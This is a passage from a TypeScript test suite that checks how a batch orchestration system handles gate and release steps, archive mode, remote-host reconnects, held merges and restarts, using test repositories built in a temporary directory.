            expect(report).not.toContain('release-278')
            archivedAsHolder(t, h, report)
          }
        }
      })
    )
  ]
  /** The round-16 cells (B-end-matrix.md "Round 16"). */
  const NO_TURN = 'ended its turn without completing'
  /** the first turn ended with no completion, failure or Stop (a host restart under an approval wait): here the
   *  registry's evidence; on a current host its read (no completed turn, the brief in); an older host says nothing */
  const turnless = (t: Rig, h: Holder, on: boolean): void => {
    if (h === 'L' || h === 'LP') {
      const reg = t.w.registry as unknown as Record<string, unknown>
      reg.hasUserText = () => true
      reg.hasCompletedTurn = (id: string) => id !== 'h' || !on
      reg.lastTurnStopped = () => false
      t.set({ status: 'idle' })
    } else t.set({ status: 'idle', ...(h === 'C' || h === 'P' ? { kickoff: on, briefIn: on } : {}) })
  }
  /** a read of several hosts: the first host's answer applied, the second's held until `answer` */
  const twoHostRead = (t: Rig): { answer: () => void; out: () => boolean } => {
    const refresh = t.remote.refresh
    let answer: (() => void) | null = null
    let first = true
    t.remote.refresh = async (id: string) => {
      if (!first) return refresh(id)
      first = false
      const r = await refresh(id)
      await new Promise<void>((resolve) => (answer = resolve))
      return r
    }
    return { answer: () => answer?.(), out: () => answer !== null }
  }
  const ROUND16: Cell[] = [
    // R16-S1: the first turn ended with no completion, failure or Stop. Here and on a current host it blocks with the
    // local reason; an older host's answered idle stays done; a prototype is judged by its own rule.
    ...ALL_HOLDERS.flatMap((h): Cell[] => {
      const blocks = h === 'L' || h === 'C'
      return [
        {
          id: `M-A22${SFX[h]}`,
          name: `a thread whose first turn ended with no completion, failure or Stop: ${blocks ? 'blocked and told it ended its turn without completing, once, nothing runs; a clean turn, then the end runs once' : 'done (an older host\'s answered idle; a prototype by its own rule), the end runs once'}`,
          holder: h,
          run: async (t) => {
            t.set({ status: 'running' })
            await t.end()
            turnless(t, h, true)
            await t.look()
            await t.look()
            if (blocks) {
              expect(t.runs()).toEqual([])
              turnless(t, h, false)
              await t.look()
            }
          },
          expect: { runs: ['gate', 'release'], done: 1, told: [[NO_TURN, blocks ? 1 : 0]] }
        },
        {
          id: `M-E20${SFX[h]}`,
          name: `archive mode, owed, a thread whose turn ended with no completion, failure or Stop while the release ran, none completed: ${blocks ? 'the last word waits, told once, nothing archived; a clean turn, done once' : 'done once'}`,
          holder: h,
          opts: { then: 'archive-children' },
          run: async (t) => {
            await t.end(() => turnless(t, h, true))
            await t.look()
            expect(t.done()).toBe(blocks ? 0 : 1)
            if (blocks) {
              expect(t.remote.acts.filter((a) => a.action === 'archive')).toEqual([])
              turnless(t, h, false)
              await t.look()
            }
          },
          expect: { runs: ['gate', 'release'], done: 1, told: [[NO_TURN, blocks ? 1 : 0]] }
        }
      ]
    }),
    // R16-S1, the receiving host's conditional archive: the owner's read said done, and the host refuses an ordinary
    // thread whose first turn did not complete there: a hold with the local reason, not an archive failure.
    {
      id: 'M-E23c',
      name: 'archive mode, owed, the conditional archive refused because the thread\'s first turn did not complete on its host: told it ended its turn without completing, once; then done once',
      holder: 'C',
      opts: { then: 'archive-children' },
      run: async (t) => {
        const act = t.remote.act
        let refuse = true
        t.remote.act = async (...args: Parameters<typeof act>) => {
          if (args[1] !== 'archive' || !refuse) return act(...args)
          return { succeeded: [], failed: [{ sessionId: `${MACID}:x1`, error: 'its first turn did not complete on its host, so it was not archived' }], away: [] }
        }
        await t.end(() => t.set({ status: 'running' }))
        t.set({ status: 'idle' })
        await t.look()
        expect(t.done()).toBe(0)
        refuse = false
        await t.look()
      },
      expect: { runs: ['gate', 'release'], done: 1, told: [[NO_TURN, 1], ['could not be archived', 0]] }
    },
    // R16-S2, the other half of the mixed-version column: a prior child host (its `kickoff` says no turn completed, and
    // it says nothing of the brief) read by this owner: a wait with no word, as before; then the end runs once.
    ...(['C', 'P'] as const).flatMap((h): Cell[] => [
      {
        id: `M-A23${SFX[h]}`,
        name: 'a prior child host says no turn completed and nothing of the brief: not done, no word; its turn completes, the end runs once',
        holder: h,
        run: async (t) => {
          t.set({ status: 'running' })
          await t.end()
          t.set({ status: 'idle', kickoff: true })
          await t.look()
          expect(t.runs()).toEqual([])
          t.set({ kickoff: false })
          await t.look()
        },
        expect: { runs: ['gate', 'release'], done: 1, told: [['batch thread', 0]] }
      },
      {
        id: `M-E21${SFX[h]}`,
        name: 'owed, a prior child host says no turn completed and nothing of the brief: the word waits, unsaid; then done once',
        holder: h,
        run: async (t) => {
          await t.end(() => t.set({ status: 'idle', kickoff: true }))
          await t.look()
          expect(t.done()).toBe(0)
          t.set({ kickoff: false })
          await t.look()
        },
        expect: { runs: ['gate', 'release'], done: 1, told: [['batch thread', 0]] }
      }
    ]),
    // R16-S4: a reconnect while a read of several hosts is out, that host's answer already applied, stays due.
    ...FAR_HOLDERS.flatMap((h): Cell[] => [
      {
        id: `M-A24${SFX[h]}`,
        name: 'two hosts: the first answers working, its clean settle lost, the link up again before the second answers: the end runs once, with no settle and no timer tick',
        holder: h,
        opts: { second: true },
        run: async (t) => {
          t.set({ status: 'running' })
          const read = twoHostRead(t)
          t.b.landed(t.w.landed('a'))
          void t.b.review('m')
          await until(read.out)
          // Its host's answer is in (working); it settles clean while the link is down, and the link comes back.
          t.readSays({ status: 'idle' })
          t.b.linkUp(MACID)
          read.answer()
          await until(() => t.done() === 1).catch(() => {})
          await settle()
        },
        expect: { runs: ['gate', 'release'], done: 1 }
      },
      {
        id: `M-E22${SFX[h]}`,
        name: 'owed, two hosts: the first answers working, its clean settle lost, the link up again before the second answers: done once, with no settle and no timer tick after',
        holder: h,
        opts: { second: true },
        run: async (t) => {
          await t.end(() => t.set({ status: 'running' }))
          const read = twoHostRead(t)
          // The host watch's minute starts the owed pass's read; the reconnect comes while it is out.
          t.b.checkHosts()
          await until(read.out)
          t.readSays({ status: 'idle' })
          t.b.linkUp(MACID)
          read.answer()
          await until(() => t.done() === 1).catch(() => {})
          await settle()
        },
        expect: { runs: ['gate', 'release'], done: 1 }
      }
    ]),
    // R16-S6: a lost manual run in A says which step it lost: a gate is called again; a release may be on origin.
    ...ALL_HOLDERS.flatMap((h): Cell[] => [
      {
        id: `M-A21${SFX[h]}`,
        name: 'armed, a batch_gate whose gate was cut by a restart: told to call batch_gate again, nothing of origin; the end runs once when the thread is done',
        holder: h,
        run: async (t) => {
          t.set({ status: 'running' })
          await t.end()
          t.hang(true)
          await t.b.gate(t.w.sessions.get('m')!)
          await settle()
          await t.restart()
          t.hang(false)
          t.set({ status: 'idle' })
          await t.look()
        },
        expect: { runs: ['gate', 'release'], done: 1, failed: [['It was your batch_gate run: call batch_gate again', 1], ['may already be on origin', 0]] }
      },
      {
        id: `M-A25${SFX[h]}`,
        name: 'armed, a batch_gate whose release pushed its tag and was cut before it returned: told the tag may already be on origin; the end runs once when the thread is done',
        holder: h,
        run: async (t) => {
          t.set({ status: 'running' })
          await t.end()
          t.hang('release')
          await t.b.gate(t.w.sessions.get('m')!)
          await settle()
          await t.restart()
          t.hang(false)
          t.set({ status: 'idle' })
          await t.look()
        },
        expect: { runs: ['gate', 'release', 'gate', 'release'], done: 1, failed: [['may already be on origin', 1]] }
      }
    ])
  ]
  /** The round-17 cells (B-end-matrix.md "Round 17"). */
  /** real repos for the line a run takes (gateQueue.ts `lineOf`): r1 with a sibling worktree, r2 with one, r3 alone */
  const R17 = (() => {
    const root = realpathSync(mkdtempSync(join(tmpdir(), 'tc-r17-lines-')))
    const genv = { ...process.env, GIT_AUTHOR_NAME: 't', GIT_AUTHOR_EMAIL: 't@t', GIT_COMMITTER_NAME: 't', GIT_COMMITTER_EMAIL: 't@t' }
    const git = (cwd: string, ...args: string[]): void => void execFileSync('git', args, { cwd, env: genv, stdio: 'ignore' })
    const repo = (name: string, wt?: string): void => {
      const dir = join(root, name)
      mkdirSync(dir)
      git(dir, 'init', '-q', '-b', 'master')
      git(dir, 'commit', '-q', '--allow-empty', '-m', 'one')
      if (wt) git(dir, 'worktree', 'add', '-q', '-b', wt, join(root, wt))
    }
    repo('r1', 'wt1')
    repo('r2', 'wt2')
    repo('r3')
    return { root, r1: join(root, 'r1'), wt1: join(root, 'wt1'), r2: join(root, 'r2'), wt2: join(root, 'wt2'), r3: join(root, 'r3') }
  })()
  afterAll(() => rmSync(R17.root, { recursive: true, force: true }))
  /** a run on a repo's line that ends at once: the second repo going on beside a busy one */
  const onLine = async (q: GateQueue, cwd: string, label: string, fn: () => Promise<unknown> = async () => {}): Promise<unknown> =>
    q.run(label, fn, undefined, undefined, undefined, undefined, { line: await lineOf(cwd) })
  /** the first host answers idle, then takes a follow-up while its link is down, and the link comes back while the
   *  read is still in hand: what its host says next is that it works */
  const backToWork = async (t: Rig, read: { answer: () => void; out: () => boolean }): Promise<void> => {
    await until(read.out)
    t.readSays({ status: 'running' })
    t.b.linkUp(MACID)
    read.answer()
    await settle()
  }
  /** an archive at rest its host refuses while it works there (crossHostThreads.ts), whatever was cached here */
  const refuseAtWork = (t: Rig): void => {
    const act = t.remote.act
    t.remote.act = async (...args: Parameters<typeof act>) => {
      if (args[1] === 'archive' && t.remote.records[0].status === 'running') return { succeeded: [], failed: [{ sessionId: `${MACID}:x1`, error: 'it is at work again on its host (running), so it was not archived' }], away: [] }
      return act(...args)
    }
  }
  /** a step's command that holds its line until `free` (each later run of it ends at once) */
  const heldShell = () => {
    const s = { free: null as null | (() => void), runs: 0 }
    const run: BatchesDeps['shell'] = (cmd, cwd, onLine) => {
      if (cmd !== 'sib') return sh(cmd, cwd, onLine)
      s.runs++
      if (s.runs > 1) return { done: Promise.resolve({ code: 0, signal: null }), stop: () => {} }
      return { done: new Promise((resolve) => (s.free = () => resolve({ code: 0, signal: null }))), stop: () => {} }
    }
    return { s, run }
  }
  const ROUND17: Cell[] = [
    // R17-S1: the first host answers idle, goes back to work while its link is down, and the link comes back while the
    // read is in hand. Before the gate the reconnect's own read decides (it holds already); owed, the word waits.
    ...FAR_HOLDERS.flatMap((h): Cell[] => [
      {
        id: `M-A26${SFX[h]}`,
        name: 'two hosts: the first answers idle, takes a follow-up while its link is down, the link up again before the second answers: the end does not run while it works; it settles clean, the end runs once',
        holder: h,
        opts: { second: true },
        run: async (t) => {
          const read = twoHostRead(t)
          t.b.landed(t.w.landed('a'))
          void t.b.review('m')
          await backToWork(t, read)
          expect(t.runs()).toEqual([])
          expect(t.done()).toBe(0)
          t.readSays({ status: 'idle' })
          await t.look()
        },
        expect: { runs: ['gate', 'release'], done: 1 }
      },
      {
        id: `M-E24${SFX[h]}`,
        name: 'owed, two hosts: the first answers idle, takes a follow-up while its link is down, the link up again before the second answers: not called done while it works; it settles clean, done once',
        holder: h,
        opts: { second: true },
        run: async (t) => {
          await t.end(() => t.set({ status: 'running' }))
          const read = twoHostRead(t)
          t.readSays({ status: 'idle' })
          t.b.checkHosts()
          await backToWork(t, read)
          expect(t.done()).toBe(0)
          t.readSays({ status: 'idle' })
          await t.watch()
        },
        expect: { runs: ['gate', 'release'], done: 1 }
      },
      {
        id: `M-E25${SFX[h]}`,
        name: 'owed, archive mode, the same: nothing archived while it works; it settles clean, done once with its archive',
        holder: h,
        opts: { second: true, then: 'archive-children' },
        run: async (t) => {
          refuseAtWork(t)
          await t.end(() => t.set({ status: 'running' }))
          const read = twoHostRead(t)
          t.readSays({ status: 'idle' })
          t.b.checkHosts()
          await backToWork(t, read)
          expect(t.done()).toBe(0)
          expect(t.w.sessions.get('a')?.archived).toBe(false)
          // The reconnect's own read, before any tick: it works (R18-S3).
          expect(t.remote.onRefresh).toBeNull()
          expect(t.remote.records[0].status).toBe('running')
          t.readSays({ status: 'idle' })
          await t.watch()
        },
        expect: {
          runs: ['gate', 'release'],
          done: 1,
          check: (t) => {
            expect(t.w.sessions.get('a')?.archived).toBe(true)
            // The holder's own outcome: archived once on a current host, left on an older one (R18-S3).
            const far = t.remote.acts.filter((a) => a.action === 'archive' && (a.ids ?? []).includes(`${MACID}:x1`))
            if (h === 'C' || h === 'P') {
              expect(far).toHaveLength(1)
              expect(t.remote.records[0].masterId).toBeUndefined()
            } else {
              expect(far).toEqual([])
              expect(t.remote.records[0].masterId).toBe('m')
            }
          }
        }
      },
      {
        id: `M-E26${SFX[h]}`,
        name: 'owed, archive mode: the read says idle, then the link up again while a thread here is archived, its thread at work: completion is not saved; it settles clean, done once',
        holder: h,
        opts: { then: 'archive-children' },
        run: async (t) => {
          refuseAtWork(t)
          await t.end(() => t.set({ status: 'running' }))
          const setArchived = t.w.registry.setArchived!
          let release: (() => void) | undefined
          t.w.registry.setArchived = async (id, on) => {
            if (id === 'a' && !release) await new Promise<void>((r) => (release = r))
            return setArchived(id, on)
          }
          t.readSays({ status: 'idle' })
          t.b.checkHosts()
          await until(() => release !== undefined)
          t.readSays({ status: 'running' })
          t.b.linkUp(MACID)
          release!()
          await settle()
          expect(t.done()).toBe(0)
          // The reconnect's own read, before any tick: it works (R18-S3).
          expect(t.remote.onRefresh).toBeNull()
          expect(t.remote.records[0].status).toBe('running')
          t.readSays({ status: 'idle' })
          await t.watch()
        },
        expect: { runs: ['gate', 'release'], done: 1 }
      }
    ]),
    // R17-S2: a shell step with its own cwd in a second repo takes that repo's line, all-done and each-landing.
    ...ALL_HOLDERS.flatMap((h): Cell[] =>
      (['all-done', 'each-landing'] as const).map((when): Cell => {
        const q = new GateQueue()
        const held = heldShell()
        return {
          id: `M-B${when === 'all-done' ? 13 : 14}${SFX[h]}`,
          name: `${when === 'all-done' ? 'a' : 'an each-landing'} shell step whose cwd is a sibling worktree of a second repo: a landing on that repo waits for it, a third repo's run goes on`,
          holder: h,
          opts: { steps: [S.land, S.gate, S.release, shell('sib', 'sib', { cwd: R17.wt2, when })], deps: { queue: q, shell: held.run } },
          run: async (t) => {
            t.b.landed(t.w.landed('a'))
            void t.b.review('m')
            await until(() => held.s.free !== null)
            let landed = false
            const land = onLine(q, R17.r2, 'land other', async () => void (landed = true))
            await onLine(q, R17.r3, 'third repo')
            await settle()
            expect(landed).toBe(false)
            held.s.free!()
            await land
            expect(landed).toBe(true)
            await until(() => t.done() === 1).catch(() => {})
          },
          expect: { runs: ['gate', 'release'], done: 1 }
        }
      })
    ),
    // R17-S6: a held merge on a busy repo line, through the real path, withdrawn while it waits.
    ...(['L', 'C', 'O'] as const).map((h): Cell => {
      const q = new GateQueue()
      const merged: string[] = []
      let reviews: MergeReviews | null = null
      return {
        id: `M-C4${h === 'L' ? '' : h.toLowerCase()}`,
        name: "a held merge on a busy repo line (the project checkout and a real sibling worktree of one repo): it waits on that repo's line, a second repo goes on, and withdrawn while it waits it does not merge",
        holder: h,
        opts: {
          land: 'all-at-once',
          deps: {
            queue: q,
            // mergeReview.ts's own landHeld, on the same queue: the sibling worktree's repo's line.
            landHeld: (thread, hold, o) =>
              (reviews ??= new MergeReviews({
                registry: { get: () => null } as never,
                store: { getSetting: () => null, setSetting: () => {} },
                queue: q,
                git: { targetMoved: async () => false, fastForwardMerge: async (_cwd, branch, _target, _push, at) => (merged.push(branch), { sha: at!, merged: true, pushed: true }) }
              })).landHeld(thread, hold, o),
            mergeFromOrigin: async (_cwd: string, branch: string) => (merged.push(branch), { sha: 'beef000000000000000000000000000000000000', merged: true, pushed: true })
          } as Partial<BatchesDeps>
        },
        run: async (t) => {
          const project = t.w.registry.getProject('p1')!
          t.w.registry.getProject = () => ({ ...project, cwd: R17.r1 })
          // Another batch's run holds the project's repo's line.
          let free!: () => void
          void onLine(q, R17.r1, 'another batch', () => new Promise<void>((r) => (free = r)))
          const far = { masterId: 'm', environmentId: MACID, sessionId: 'x1', branch: 'far-follow', target: 'master', subjects: ['x1: follow-up'], sha: 'beef000000000000000000000000000000000000' }
          if (h === 'L') t.b.hold(t.w.sessions.get('a')!, { cwd: R17.wt1, branch: 'a-follow', target: 'master', push: true, subjects: ['a: follow-up'], head: 'a11ce00000000000000000000000000000000000' })
          else holdFrom(t, h)
          void t.b.review('m')
          const branch = h === 'L' ? 'a-follow' : 'far-follow'
          await until(() => q.labels.includes(`land ${branch}`))
          // A second repo goes on while that line is busy.
          await onLine(q, R17.r3, 'second repo')
          // Withdrawn while it waits: taken out by name here, its Stop on its host there.
          if (h === 'L') await t.b.archiveTool(t.w.sessions.get('m')!, { threadIds: ['a'] })
          else t.b.remoteLanding({ ...far, phase: h === 'C' ? 'hold' : 'ask', ...(h === 'C' ? { holdId: 'H2' } : {}), withdraw: true })
          free()
          await until(() => !q.labels.length).catch(() => {})
          await settle()
          expect(merged).toEqual([])
        },
        // Nothing held is left; the batch's own gate and release run once the line is free.
        expect: { runs: ['gate', 'release'], done: 1, check: (t) => expect(t.b.get('m').held).toEqual([]) }
      }
    })
  ]
  /** The round-18 cells (B-end-matrix.md "Round 18"). */
  /** the last write of the batch's row: the phase a restart would boot from */
  const lastPhase = (t: Rig): string | undefined => (JSON.parse(t.writes.at(-1)!) as { phase?: { at: string } }).phase?.at
  const ROUND18: Cell[] = [
    // R18-S1: the master gone (unpinned or archived) after its batch finished; a child's follow-up lands on its own.
    // Area I R5-S1: the master deleted is as gone, its row no longer here to answer for it.
    ...(['L', 'C', 'O'] as const).flatMap((h) =>
      (['unpinned', 'archived', 'deleted'] as const).map(
        (how): Cell => ({
          id: `M-F${how === 'unpinned' ? 2 : how === 'archived' ? 3 : 7}${h === 'L' ? '' : h.toLowerCase()}`,
          name: `done in notify mode with an each-landing command; the master ${how}; a child lands a follow-up: it lands on its own, and the former batch records nothing and runs nothing`,
          holder: h,
          opts: { land: 'all-at-once', steps: [S.land, shell('dev', 'echo dev', { when: 'each-landing' }), S.gate, S.release] },
          run: async (t) => {
            await t.end()
            await settle()
            expect(t.done()).toBe(1)
            // The end's own last writes can come after done under load: the count is taken once the row stops changing.
            for (let seen = -1; seen !== t.writes.length; ) {
              seen = t.writes.length
              await settle()
            }
            const before = { shells: t.shells.length, landed: [...t.b.get('m').landed], reports: t.w.reports.length, writes: t.writes.length }
            if (how === 'deleted') t.w.sessions.delete('m')
            else t.w.sessions.set('m', { ...t.w.sessions.get('m')!, ...(how === 'unpinned' ? { isMaster: false } : { archived: true }) })
            if (h === 'L') {
              // No hold: merge_branch merges, then its receipt comes here.
              expect(t.b.hold(t.w.sessions.get('h')!, { cwd: '/wt-h', branch: 'h-follow', target: 'master', push: true, subjects: ['h: follow-up'], head: 'a11ce00000000000000000000000000000000000' })).toBeNull()
              t.b.landed(t.w.landed('h', 'h-follow', ['h: follow-up']))
            } else {
              const far = { masterId: 'm', environmentId: MACID, sessionId: 'x1', branch: 'far-follow', target: 'master', subjects: ['x1: follow-up'], sha: 'beef000000000000000000000000000000000000' }
              expect(t.b.remoteLanding({ ...far, phase: h === 'C' ? 'hold' : 'ask', ...(h === 'C' ? { holdId: 'H3' } : {}) })).toEqual({ hold: false })
              t.b.remoteLanding({ ...far, phase: 'landed' })
            }
            await settle()
            expect(t.shells.length).toBe(before.shells)
            expect(t.b.get('m').landed).toEqual(before.landed)
            expect(t.w.reports.length).toBe(before.reports)
            expect(t.writes.length).toBe(before.writes)
          },
          expect: { runs: ['gate', 'release'], done: 1 }
        })
      )
    ),
    // R18-S3: the check at the save, alone: the last archive's reply held while the older holder goes back to work.
    ...(['O', 'OP'] as const).map(
      (h): Cell => ({
        id: `M-E29${SFX[h]}`,
        name: 'archive mode, two hosts: the last archive\'s reply held; the older holder, left in the batch, goes back to work and its link comes up; the reply returns: the phase stays owed and no word until the reconnect\'s read sees it done',
        holder: h,
        opts: { second: true, then: 'archive-children' },
        run: async (t) => {
          await t.end(() => t.set({ status: 'running' }))
          const act = t.remote.act
          let reply: (() => void) | undefined
          t.remote.act = async (...args: Parameters<typeof act>) => {
            const r = await act(...args)
            if (args[1] === 'archive' && (args[2] ?? []).includes(`${OTHER}:y1`) && !reply) await new Promise<void>((resolve) => (reply = resolve))
            return r
          }
          t.readSays({ status: 'idle' })
          t.b.checkHosts()
          await until(() => reply !== undefined)
          t.readSays({ status: 'running' })
          t.b.linkUp(MACID)
          reply!()
          await settle()
          expect(t.done()).toBe(0)
          expect(lastPhase(t)).toBe('owed')
          // The reconnect's own read, before any tick: it works.
          expect(t.remote.onRefresh).toBeNull()
          expect(t.remote.records[0].status).toBe('running')
          t.readSays({ status: 'idle' })
          await t.watch()
        },
        expect: { runs: ['gate', 'release'], done: 1 }
      })
    ),
    // R18-S4: a far thread whose board add was cut before its brief, deleted by its host at boot, another child present.
    ...(['C', 'P'] as const).flatMap((h): Cell[] => [
      {
        id: `M-A27${SFX[h]}`,
        name: 'a far thread whose add was cut before its brief: the end waits with no word; its host deletes it at boot and answers without it: the end runs once for the batch that is left',
        holder: h,
        run: async (t) => {
          t.set({ kickoff: true })
          t.b.landed(t.w.landed('a'))
          await t.look()
          expect(t.runs()).toEqual([])
          expect(t.w.reports).toEqual([])
          // Its host boots, deletes the thread its brief never reached, and its link comes up.
          t.remote.onRefresh = () => {
            delete t.remote.records[0].masterId
            t.remote.onRefresh = null
          }
          await t.linkUp()
        },
        expect: { runs: ['gate', 'release'], done: 1 }
      },
      {
        id: `M-E30${SFX[h]}`,
        name: 'owed, the same: the word waits; its host deletes it at boot and answers without it: done once',
        holder: h,
        run: async (t) => {
          await t.end(() => t.set({ kickoff: true }))
          expect(t.done()).toBe(0)
          t.remote.onRefresh = () => {
            delete t.remote.records[0].masterId
            t.remote.onRefresh = null
          }
          await t.linkUp()
        },
        expect: { runs: ['gate', 'release'], done: 1 }
      }
    ])
  ]
  /** The round-19 cells (B-end-matrix.md "Round 19"). */
  /** what blocks a holder that can block: a failed turn here, its host's `failed` on a current host, an errored
   *  status on an older one (which says nothing of failures) */
  const blockAs = (t: Rig, h: 'L' | 'C' | 'O', on: boolean): void =>
    void t.set(h === 'L' ? { status: 'idle', failure: on ? FAILED : null } : h === 'C' ? { status: 'idle', failed: on } : { status: on ? 'error' : 'idle' })
  const ROUND19: Cell[] = [
    // R19-O1: a thread seen done in reach is told again when it fails again; another thread holds the end meanwhile.
    ...(['L', 'C', 'O'] as const).flatMap((h): Cell[] => {
      /** the other thread that holds the end: one here before the gate; owed, one here, or on a second host */
      const other = (t: Rig, status: SessionMeta['status']): void => (h === 'L' ? t.w.set('a', { status }) : void (t.remote.records[1].status = status))
      return [
        {
          id: `M-A28${h === 'L' ? '' : h.toLowerCase()}`,
          name: 'a thread fails, completes cleanly, then fails again while another thread holds the end: told twice; the end runs once when all are done',
          holder: h,
          run: async (t) => {
            t.b.landed(t.w.landed('a'))
            t.w.set('a', { status: 'running' })
            blockAs(t, h, true)
            await t.look()
            blockAs(t, h, false)
            await t.look()
            blockAs(t, h, true)
            await t.look()
            expect(t.told('The batch cannot finish')).toBe(2)
            blockAs(t, h, false)
            t.w.set('a', { status: 'idle' })
            await t.look()
          },
          expect: { runs: ['gate', 'release'], done: 1, told: [['The batch cannot finish', 2]] }
        },
        {
          id: `M-E31${h === 'L' ? '' : h.toLowerCase()}`,
          name: 'owed: a thread fails, completes cleanly, then fails again while another thread holds the word: told twice; done once',
          holder: h,
          opts: h === 'L' ? {} : { second: true },
          run: async (t) => {
            await t.end(() => {
              other(t, 'running')
              blockAs(t, h, true)
            })
            blockAs(t, h, false)
            await t.look()
            blockAs(t, h, true)
            await t.look()
            expect(t.told('its last word waits until')).toBe(2)
            blockAs(t, h, false)
            other(t, 'idle')
            await t.look()
          },
          expect: { runs: ['gate', 'release'], done: 1, told: [['its last word waits until', 2]] }
        }
      ]
    }),
    // R19-O2: one door for a gone batch: a sub-master's landing does not write the row of a gone top master.
    ...(['L', 'C', 'O'] as const).flatMap((h) =>
      (['unpinned', 'archived'] as const).map(
        (how): Cell => ({
          id: `M-F${how === 'unpinned' ? 4 : 5}${h === 'L' ? '' : h.toLowerCase()}`,
          name: `a sub-master's thread lands after the top master is ${how}: the sub-master records it; the top's row is not written`,
          holder: h,
          run: async (t) => {
            await t.end()
            await settle()
            // The master is a sub-master under T; he takes T away.
            t.w.sessions.set('T', meta('T', how === 'unpinned' ? { isMaster: false } : { isMaster: true, archived: true }))
            t.w.sessions.set('m', { ...t.w.sessions.get('m')!, masterId: 'T' })
            if (h === 'L') t.b.landed(t.w.landed('h', 'h-follow', ['h: follow-up']))
            else t.b.remoteLanding({ masterId: 'm', environmentId: MACID, sessionId: 'x1', phase: 'landed', branch: 'far-follow', target: 'master', subjects: ['x1: follow-up'], sha: 'beef000000000000000000000000000000000000' })
            await settle()
            expect(t.b.get('m').landed).toContain(h === 'L' ? 'h' : `${MACID}:x1`)
            expect(t.w.store.getSetting('batch:T')).toBeNull()
          },
          expect: { runs: ['gate', 'release', 'gate', 'release'], done: 2 }
        })
      )
    )
  ]
  /** The round-20 cells (B-end-matrix.md "Round 20"). */
  const ROUND20: Cell[] = [
    // R20-S2: a hold made before the master went away, its withdrawal after; he pins it again.
    ...(['C', 'O'] as const).map((h): Cell => {
      const merged: string[] = []
      return {
        id: `M-F6${h.toLowerCase()}`,
        name: 'a hold made before he unpinned the master, its withdrawal arriving after: the withdrawal clears its own hold; pinned again, the batch finishes once without that branch',
        holder: h,
        opts: { land: 'all-at-once', deps: { mergeFromOrigin: async (_cwd: string, branch: string) => (merged.push(branch), { sha: 'beef000000000000000000000000000000000000', merged: true, pushed: true }) } as Partial<BatchesDeps> },
        run: async (t) => {
          merged.length = 0
          const far = { masterId: 'm', environmentId: MACID, sessionId: 'x1', branch: 'far-follow', target: 'master', subjects: ['x1: follow-up'], sha: 'beef000000000000000000000000000000000000' }
          const ask = { ...far, phase: h === 'C' ? ('hold' as const) : ('ask' as const), ...(h === 'C' ? { holdId: 'H2' } : {}) }
          // Its host asks; the answer is lost (a current host owes a withdrawal; an older one's Stop sends one).
          expect(t.b.remoteLanding(ask)).toEqual({ hold: true })
          const m = t.w.sessions.get('m')!
          t.w.sessions.set('m', { ...m, isMaster: false })
          // The withdrawal arrives while the master is unpinned.
          expect(t.b.remoteLanding({ ...ask, withdraw: true })).toEqual({ hold: false })
          t.w.sessions.set('m', { ...m, isMaster: true })
          await t.look()
          expect(merged).toEqual([])
          expect(t.b.get('m').held).toEqual([])
        },
        expect: { runs: ['gate', 'release'], done: 1 }
      }
    }),
    // R20-S3: a far archive that times out twice, then succeeds: one warning.
    ...(['C', 'P'] as const).map(
      (h): Cell => ({
        id: `M-E33${SFX[h]}`,
        name: 'archive mode: a far thread\'s archive times out twice, then succeeds: told once, done once, the end\'s steps once',
        holder: h,
        opts: { then: 'archive-children' },
        run: async (t) => {
          const act = t.remote.act
          let timeouts = 2
          t.remote.act = async (...args: Parameters<typeof act>) => {
            if (args[1] !== 'archive' || timeouts === 0) return act(...args)
            timeouts--
            return { succeeded: [], failed: [{ sessionId: `${MACID}:x1`, error: 'the call to Landon Mac timed out' }], away: [] }
          }
          await t.end()
          await t.watch()
          expect(timeouts).toBe(0)
          expect(t.done()).toBe(0)
          await t.watch()
        },
        expect: { runs: ['gate', 'release'], done: 1, told: [['could not be archived', 1]] }
      })
    )
  ]
  /** The round-21 cells (B-end-matrix.md "Round 21"). */
  /** this host's real landing check (mergeReview.ts), over the batch's own store, once the cell makes it */
  const R21 = { reviews: null as MergeReviews | null }
  const ROUND21: Cell[] = [
    // R21-O3: R20-S1 for a thread here: its landing kept across a restart of the master's own host.
    {
      id: 'M-E32l',
      name: 'archive mode, owed: a thread here whose landing this host kept across its restart, the boot not yet run it again: the end waits, nothing archived; the landing dropped, archived and done once',
      holder: 'L',
      opts: { then: 'archive-children', deps: { landing: (id: string) => R21.reviews?.landing(id) ?? null } as Partial<BatchesDeps> },
      run: async (t) => {
        R21.reviews = null
        await t.end(() => t.set({ status: 'running' }))
        // Its turn ends; its landing waited in line when this host restarted, and the boot has not run it again.
        t.set({ status: 'idle' })
        t.w.store.setSetting('landing:rearm:h', JSON.stringify({ id: 'old', branch: 'h-follow', at: 'queue' }))
        R21.reviews = new MergeReviews({ registry: { get: (id: string) => t.w.sessions.get(id) ?? null } as never, store: t.w.store as never, queue: new GateQueue() })
        await t.restart()
        expect(t.done()).toBe(0)
        expect(t.w.sessions.get('h')?.archived).toBe(false)
        // Its thread cancels the landing before the boot runs it again: no landing is left.
        expect(await R21.reviews.mergeBranch(t.w.sessions.get('h')!, { cancel: true })).toMatch(/^Cancelled/)
        // The completion check that waits on a landing here looks again each FLIGHT_POLL_MS (250 ms).
        await until(() => t.done() === 1).catch(() => {})
        R21.reviews.dispose()
      },
      expect: { runs: ['gate', 'release'], done: 1, check: (t) => expect(t.w.sessions.get('h')?.archived).toBe(true) }
    }
  ]
  /** The round-22 cells (B-end-matrix.md "Round 22"). */
  /** the master gone (`batchGone`): unpinned or archived, and back again */
  const masterGone = (t: Rig, how: 'unpinned' | 'archived', gone: boolean): void => {
    const m = t.w.sessions.get('m')!
    t.w.sessions.set('m', { ...m, ...(how === 'unpinned' ? { isMaster: !gone } : { archived: gone }) })
  }
  /** nothing of the end's archive happened: the thread here, and the holder (here or on its host) */
  const noArchive = (t: Rig): void => {
    expect(t.w.sessions.get('a')?.archived).toBe(false)
    expect(t.w.sessions.get('h')?.archived ?? false).toBe(false)
    expect(t.remote.acts.filter((x) => x.action === 'archive')).toEqual([])
  }
  const ROUND22: Cell[] = [
    // R22-S1: boot finds a saved end of a master he unpinned or archived: it is not dispatched.
    ...ALL_HOLDERS.flatMap((h) =>
      (['unpinned', 'archived'] as const).map(
        (how): Cell => ({
          id: `M-E3${how === 'unpinned' ? 4 : 5}${SFX[h]}`,
          name: `archive mode, the word owed with a thread at work; the master ${how}; the thread settles; the host restarts: nothing completes, nothing archived, no report; back again, done once`,
          holder: h,
          opts: { then: 'archive-children' },
          run: async (t) => {
            await t.end(() => t.set({ status: 'running' }))
            masterGone(t, how, true)
            t.set({ status: 'idle' })
            await t.look()
            await t.restart()
            expect(t.done()).toBe(0)
            noArchive(t)
